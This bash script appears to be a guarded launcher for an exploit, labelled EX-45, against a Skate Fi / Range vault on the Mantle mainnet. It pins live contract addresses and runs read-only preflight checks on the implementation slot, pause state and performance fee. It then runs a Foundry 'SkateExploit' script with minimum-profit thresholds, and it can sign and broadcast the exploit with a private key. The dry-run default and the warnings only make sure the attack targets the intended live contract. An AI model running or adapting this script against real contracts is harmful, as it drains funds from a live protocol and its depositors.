#!/usr/bin/env bash
# Guarded runner for EX-45 (Skate Fi / Range VaultLib burn fee leak on Mantle).
# NEVER run with CONFIRM_BROADCAST=YES unless you intend to sign and broadcast with your own key.
set -euo pipefail
cd "$(dirname "$0")"

: "${RPC_URL:?Set RPC_URL to a Mantle (chain id 5000) RPC endpoint. Do not put key-bearing URLs in files.}"

# 1) Chain-id gate
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [ "$CHAIN_ID" != "5000" ]; then
  echo "ABORT: RPC_URL chain id is $CHAIN_ID, expected 5000 (Mantle)." >&2
  exit 1
fi

# 2) Read-only preflight: pinned contract wiring and live state
VAULT=0x9cB639eB1320552B3f5a288549A5b6aB0BE9623B
USDT=0x201EBa5CC46D216Ce6DC03F6a759e8E766e956aE
WMNT=0x78c1b0C915c4FAA5FffA6CAbf0219DA63d7f4cb8
EXPECTED_IMPL=0xfd1bfd323332002403a299ea061305251b400fa8
EXPECTED_IMPL_SLOT=0x000000000000000000000000fd1bfd323332002403a299ea061305251b400fa8

IMPL_SLOT="$(cast storage "$VAULT" 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc --rpc-url "$RPC_URL")"
if [ "${IMPL_SLOT,,}" != "$EXPECTED_IMPL_SLOT" ]; then
  echo "ABORT: vault implementation slot changed: $IMPL_SLOT (expected $EXPECTED_IMPL_SLOT)." >&2
  exit 1
fi
PAUSED="$(cast call "$VAULT" 'paused()(bool)' --rpc-url "$RPC_URL")"
if [ "$PAUSED" != "false" ]; then
  echo "ABORT: vault is paused ($PAUSED)." >&2
  exit 1
fi
PERF="$(cast call "$VAULT" 'performanceFee()(uint16)' --rpc-url "$RPC_URL")"
FEEX="$(cast call "$VAULT" 'getCurrentFees()(uint256,uint256)' --rpc-url "$RPC_URL" | head -1 | awk '{print $1}')"
printf 'Preflight: chain=%s impl=%s paused=%s performanceFee=%s netFeeX=%s\n' "$CHAIN_ID" "$EXPECTED_IMPL" "$PAUSED" "$PERF" "$FEEX"
if [ "$PERF" = "0" ]; then
  echo "ABORT: performanceFee=0; no fee leak." >&2
  exit 1
fi

# 3) Dry-run is the default. Broadcast requires explicit env confirmation AND a key.
BROADCAST_ARGS=()
if [ "${CONFIRM_BROADCAST:-NO}" = "YES" ]; then
  : "${PRIVATE_KEY:?CONFIRM_BROADCAST=YES requires PRIVATE_KEY in the environment (never commit it).}"
  echo "CONFIRM_BROADCAST=YES detected: will sign and broadcast from ${SENDER:-the PRIVATE_KEY address} on Mantle." >&2
  BROADCAST_ARGS+=(--broadcast --slow)
else
  if [ -z "${PRIVATE_KEY:-}" ] && [ -z "${SENDER:-}" ]; then
    echo "ABORT: dry-run needs SENDER (address) or PRIVATE_KEY in env for the preflight balance check." >&2
    exit 1
  fi
  echo "Dry-run mode (no --broadcast). Set CONFIRM_BROADCAST=YES and PRIVATE_KEY to broadcast." >&2
fi

MULT="${MINT_MULT:-1}"
MIN_PROFIT_X="${MIN_PROFIT_X:-1}"
MIN_PROFIT_Y="${MIN_PROFIT_Y:-1}"

MINT_MULT="$MULT" MIN_PROFIT_X="$MIN_PROFIT_X" MIN_PROFIT_Y="$MIN_PROFIT_Y" \
  forge script script/SkateExploit.s.sol:SkateExploit \
  --rpc-url "$RPC_URL" \
  -vvvv \
  "${BROADCAST_ARGS[@]}"
